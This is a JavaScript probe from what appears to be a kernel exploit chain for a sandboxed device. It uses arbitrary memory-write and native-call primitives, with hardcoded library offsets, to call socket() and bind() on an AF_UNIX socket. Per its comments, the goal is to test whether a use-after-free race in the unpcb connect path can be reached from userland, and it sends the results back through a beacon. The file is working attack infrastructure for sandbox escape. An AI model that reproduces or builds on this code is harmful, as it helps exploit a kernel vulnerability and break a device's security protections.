// probe253 — AF_UNIX bind gate on an untested writable-looking directory.
// The 0x93 UNP_CONNECTING race (userland-reachable unpcb UAF) needs a path we
// can bind a listener on. probe90 tried /tmp,/user,/dev/shm,/data,/user/home
// but never /system_tmp or /av_contents, and its bind errno was masked.
//
// Round 0: socket(AF_UNIX, SOCK_STREAM) -> fd
// Round 1: bind(fd, "/system_tmp/p253_<nonce>") + errno()
// One path per run so POC_ERRNO is the bind errno:
//   0    -> writable, race is reachable
//   1    -> sandbox filter denies bind
//   13   -> directory not writable
//   30   -> read-only filesystem
//   2    -> path component missing
const P253_PATH = '/system_tmp/p253_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let P253_fd = -1, P253_bind = -2;

function P253_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function P253_sa(path) {
  const p = malloc(2 + path.length + 1);
  write8(p, 2 + path.length + 1); // sun_len
  write8(p + 1, 1);              // AF_UNIX
  for (let i = 0; i < path.length; i++) write8(p + 2 + i, path.charCodeAt(i) & 0xff);
  write8(p + 2 + path.length, 0);
  return { p, len: 2 + path.length + 1 };
}
function poc_prepare() {
  globalThis.P253_SA = P253_sa(P253_PATH);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lk + rva;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { address: S(0x1bb10), args: [1, 1, 0], tag: 'srv' }, // socket(97)
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P253_prev(1);
  P253_fd = fdN === null ? -1 : Number(fdN);
  const sa = globalThis.P253_SA;
  return [
    { address: S(0x1d210), args: [P253_fd, sa.p, sa.len], tag: 'bind' }, // bind(104)
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 2; }
function poc_finish() {
  const v = globalThis.POC_PREV;
  if (v && v[1] !== null && v[1] !== undefined) P253_bind = Number(BigInt.asIntN(64, v[1]));
  beacon('P253', `path=${P253_PATH}|fd=${P253_fd}|bind=${P253_bind}`);
}
